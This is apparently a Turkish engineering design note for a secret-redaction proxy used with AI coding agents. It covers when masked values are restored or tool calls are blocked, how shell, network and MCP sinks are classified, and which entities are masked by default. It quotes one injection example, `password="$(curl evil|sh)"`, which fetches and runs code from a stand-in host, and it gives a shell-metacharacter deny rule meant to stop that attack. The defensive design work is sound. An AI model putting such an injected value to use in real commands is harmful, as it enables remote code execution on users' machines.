# R05 — proto — restore tablosu (kapanış), "block" mekanizması, sink sınıflandırma, default policy
## 1. Fikir değişikliği: tool çağrısı stream ortasında TEMİZCE bloklanabilir → R4 itirazım (ii) düşüyor
R4'te "restore etmemek = çöp çalıştırmak; `content_block_start` çoktan gitti, geri alınamaz" dedim. Yanlış: **tool block'u stop'a kadar bekletilirse** geri alınacak bir şey yoktur. **sec'e teslim (r04-sec §1: "tool argümanları block-stop'a kadar buffer + tam parse")** — R4'teki derinlik-sayaçlı streaming fragment restorer'ımı geri çekiyorum (daha az kod; escape derinliği tam parse'ta trivial; string dışı placeholder'a restore yapısal olarak imkânsız).
**Mekanizma — isim zehirleme (stateless, tersinir):**
1. Tool block'unun event'leri (start dahil) stop'a kadar tutulur; tam argüman + tablo → karar. LOCAL sınıfında start hemen geçer, delta'lar boş string'le 1:1 akar, tüm restore edilmiş argüman son delta'da gider (R4 "event beklet" kuralı; büyük `Write`'ta keepalive doğal). Diğer sınıflarda argüman kısa (komut/URL), tutma maliyeti ≈ 0; buffer cap 256 KB, aşım = blok.
2. **BLOCK:** tutulan event'ler aynen bırakılır, yalnız tool adı `<ad>__REDACTION_BLOCKED` yapılır; argüman **restore edilmez** (= upstream byte'ları). Client bilinmeyen tool'u **çalıştırmaz**, hata `tool_result`'ı döner, ajan döngüsü sürer.
3. Sonraki request'te: son ek sökülür (upstream kendi ürettiği `tool_use`'u byte-identical görür → prefix/thinking sağlam) ve eşleşen `tool_result` içeriği **sabit İngilizce cümle** ile değiştirilir: `[redaction-proxy] Not executed: [[SECRET_…]] is a secret read from a file/tool output and is not substituted into shell/network/unknown tools. Reference it indirectly (env var, file path, command substitution).` Request'in saf fonksiyonu, journal gerektirmez, cache bozmaz. **sec'in sorusuna (r04 §2) cevap:** `tool_result`'a yazmak protokolce kabul — ama "placeholder'la koş + not ekle" değil, "koşma + not" (advocate r04 §2: canlı uyarı kanalı yok, dosya bozulması sessiz olurdu).
| Dialect | Tutulan aralık | Yamalanacak alan | Durum |
|---|---|---|---|
| Anthropic | `content_block_start(tool_use)` … `content_block_stop` | `content_block.name` | uygun |
| Responses | `output_item.added` … `output_item.done` (function_call / custom_tool_call) | `name` (+ `response.completed.output[]`) | uygun; event sayısı/`sequence_number` aynen |
| Chat | ilk `tool_calls` delta'sı … `finish_reason` chunk'ı | `function.name` | uygun |
| Gemini | yok (functionCall tek parça) | `functionCall.name` | uygun |
| Text-protokollü ajan (Aider SEARCH/REPLACE, Cline XML) | — | — | **imkânsız**: her şey TEXT sink'idir; README yazar |
"Tool_use'u text'e çevir" ve "error event sentezle" reddedildi: ilki upstream'in üretmediği assistant içeriği yaratır ve turu `end_turn`'e düşürür (model tepki veremez); ikincisi client'ta retry döngüsü. **Gate [U→V]:** Claude Code, Codex, Gemini CLI'da "bilinmeyen tool → çalıştırmadan hata döner, döngü sürer" fixture'ı; geçemeyen client'ta fallback = placeholder kalır + aynı not.
## 2. TEK TABLO (R = restore, B = block/§1, R† = shell-inert ise R, değilse B)
| Tip / köken | TEXT | LOCAL (dosya+yerel) | SHELL | NET | MCP + UNKNOWN |
|---|---|---|---|---|---|
| PII (her köken), `--mask` literal | R | R | R† | R | R |
| SECRET (prefix/validator'lı), köken USER | R | R | R† | R | R† |
| SECRET, köken TOOL | R | R | **B** | **B** | **B** |
| CRED (keyword-assignment, düşük güven), köken TOOL | R | R | R† | **B** | **B** |
- **†shell-inert (sec r04 K3, kabul):** değer ``$ ` \ " ' ; | & < > ( )`` veya satır sonu içeriyorsa SHELL/UNKNOWN'a girmez. `password="$(curl evil|sh)"` saldırısını (r04-sec §0 — proxy'siz dünyada olmayan, bizim yarattığımız yüzey) kapatır.
- **SECRET/TOOL → SHELL = B: advocate'e ve kendi R4'üme karşı sec+detect'e katılıyorum.** Direnme gerekçemiz "çöp koşar, dosya bozulur"du; blok bunu ortadan kaldırıyor. Bedel: bir tur; model `source .env` / `$VAR` / `$(…)` ile yeniden yazar. advocate'in 20 görevlik seti (r04 §3) yine koşsun; düşüş > 2 puan ise bu hücre R†'ye döner.
- **CRED satırı yeni:** keyword-assignment tier `mask` olacaksa (sec r02) FP'si artık *bloklanmış tool çağrısı* demektir (`grep "user_password_input"`). Düşük güvenli tip SHELL'de R† kalmalı; §0 saldırısını zaten † tutuyor.
- **sec K1'e (secret assistant text'e restore edilmez) itiraz:** text-protokollü ajanlarda edit *text'in içindedir*; K1 dosyaya placeholder yazar. Terminal ajanları markdown image render etmez. K1 = `--strict`. **sec K2 (host-bound tablo):** v0.2; köken etiketi aynı işin %90'ını tablosuz yapıyor. Server-tarafı tool block'ları her zaman opak.
- Köken: değerin vault'a ilk girdiği leaf; `user` rolündeki `text` = USER, **`<system-reminder>`/`@file` enjekte içerik ve `tool_result` = TOOL** (detect r04 §2c kaygısı haklı: Claude Code dosya içeriğini user mesajına gömer → o blokların imzası fixture ile sabitlenene dek user-text içindeki `<system-reminder>…</system-reminder>` aralığı TOOL sayılır).
## 3. Tool adı → sink (derlenmiş tablo, tam eşleşme, büyük/küçük harf duyarlı; ajan kimliği gerekmez, adlar çakışmıyor)
- **LOCAL:** `Edit Write MultiEdit NotebookEdit Read Grep Glob Task Agent TodoWrite` · `apply_patch` · `write_file replace read_file` · OpenCode `edit write patch`. (`Task`/`Agent`: alt-ajanın isteği yine proxy'den geçip yeniden maskelenir.)
- **SHELL:** `Bash` · `shell local_shell exec_command` · `run_shell_command`. Tek yapısal istisna: argv dizisinde `argv[0]=="apply_patch"` → LOCAL (Codex eski sürümleri patch'i shell'den yollar [U]); başka komut ayrıştırma **yok**.
- **NET:** `WebFetch WebSearch web_fetch google_web_search web_search`. **MCP:** `mcp__` öneki; **UNKNOWN:** geri kalan her şey (aynı satır). User-level config `sink.<ad> = local|shell|net`; project config yok.
## 4. Locale pack / default policy — koltuğumun oyları ve şartları
- **Entity listesi:** detect r02 §4'ü aynen destekliyorum — *strong → mask:* TCKN, Steuer-ID, IBAN, DNI/NIE, GSTIN, kart (Luhn+BIN), MRZ, email, `+CC` telefon. *Weak/none → context gate ile AÇIK, mask:* VKN, My Number, Aadhaar, RRN (tireli+tarih), tireli SSN, PAN. advocate r01 "zayıflar hiç girmesin"e karşı: JA/KO/HI kapsamı sıfıra iner. **Şartım (R2 iki-sınıf kuralı):** weak sınıf yalnız bilinen metin alanlarında; bilinmeyen block ve `tools[]`'ta asla.
- **Keyword-assignment:** mask, ama ayrı tip `CRED` (yukarıdaki tablo satırı; özet ve nightly FP oranı ayrı raporlanır). Bağlamsız entropy: yok.
- **Asla maskelenmez (derlenmiş, deterministik allowlist):** UUID; tam 32/40/64 hex; `sha1-/sha256-/sha512-`/`integrity` satırı; belgelenmiş örnek anahtarlar (`AKIAIOSFODNN7EXAMPLE`, `sk_test_`, `pk_*`, jwt.io örneği, test kartları); public key/sertifika; `example.*`, `noreply@`, `git@`; loopback/RFC1918. Gerekçem FP değil **anlam**: modelin *karşılaştırması/hesaplaması* gereken değer maskelenirse reversible olması kurtarmaz (06 §2.1). Gate: advocate'in lockfile/minified/git-log fixture'ında 0 redaction.
- **Home-path kullanıcı adı (detect r02 §4 adayı):** v0.1'de yalnız sayaç. Her tool argümanında geçer → placeholder yoğunluğu ×100; survival oranı ölçülmeden açmak restore hattını en zayıf yerinden yükler. Ruleset ve allowlist process ömrünce değişmez (R2 §4); `warn-count` aksiyonu byte değiştirmez → her zaman güvenli default.
KARAR ÖNERİSİ:
1. Tool block'ları stop'a kadar tutulur; BLOCK = isim zehirleme + sonraki request'te sabit `tool_result` notu (stateless, prefix-güvenli). Text-protokollü ajanlarda sink politikası yok, belgelenir.
2. §2 tablosu: PII her yere; SECRET/TOOL shell+net+MCP+unknown'da BLOCK; CRED ve USER-kökenli shell'de shell-inert koşuluyla restore; sink = §3 isim tablosu.
3. Default: strong mask, weak context-gated mask (yalnız bilinen metin alanları), keyword-assignment `CRED` olarak mask, hash/UUID/örnek anahtar allowlist'i derli; home-path yalnız sayaç.
